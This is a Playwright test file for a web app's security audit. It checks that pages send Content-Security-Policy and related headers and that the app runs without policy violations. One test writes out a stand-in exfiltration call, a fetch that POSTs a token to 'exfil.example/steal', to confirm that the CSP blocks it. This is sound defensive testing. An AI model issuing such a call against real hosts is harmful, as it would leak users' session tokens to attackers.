// Security headers (architecture audit #7): every page ships a CSP that limits
// where a script could send the session token, and refuses framing and sniffing.
// The rest of the suite running clean under this CSP is the proof it doesn't
// break the app; this spec pins the headers and that violations are reported.
import { connectDemoCar, expect, test, useStandIns } from "./fixtures";

test("pages send the security headers", async ({ page, context }) => {
  await useStandIns(context, { mode: "ok" });
  const res = await page.goto("/home");
  const h = res!.headers();
  const csp = h["content-security-policy"];
  expect(csp).toContain("frame-ancestors 'none'");
  expect(csp).toContain("object-src 'none'");
  expect(csp).toContain("base-uri 'self'");
  expect(csp).not.toContain("'unsafe-eval'"); // production build
  const connect = csp.split(";").map((d) => d.trim()).find((d) => d.startsWith("connect-src"))!;
  expect(connect).toContain("'self'");
  expect(connect).toContain("ws://127.0.0.1:8765");
  expect(connect).not.toContain("*");
  expect(h["x-content-type-options"]).toBe("nosniff");
  expect(h["x-frame-options"]).toBe("DENY");
  expect(h["referrer-policy"]).toBe("strict-origin-when-cross-origin");
  expect(h["x-powered-by"]).toBeUndefined();
});

test("a script can't send data to another origin", async ({ page, context }) => {
  await useStandIns(context, { mode: "ok" });
  const violations: string[] = [];
  page.on("console", (m) => {
    if (/Content Security Policy/i.test(m.text())) violations.push(m.text());
  });
  await page.goto("/home");
  const blocked = await page.evaluate(async () => {
    try {
      await fetch("https://exfil.example/steal", { method: "POST", body: "token" });
      return false;
    } catch {
      return true;
    }
  });
  expect(blocked).toBe(true);
  expect(violations.join("\n")).toContain("exfil.example");
});

test("the app runs with no CSP violations: home, a job and the demo car", async ({ page, context }) => {
  await useStandIns(context, { mode: "ok" });
  const violations: string[] = [];
  page.on("console", (m) => {
    if (/Content Security Policy/i.test(m.text())) violations.push(m.text());
  });
  await page.goto("/home");
  await page.goto("/jobs/j1");
  await connectDemoCar(page);
  await page.goto("/jobs/j1/live");
  expect(violations).toEqual([]);
});
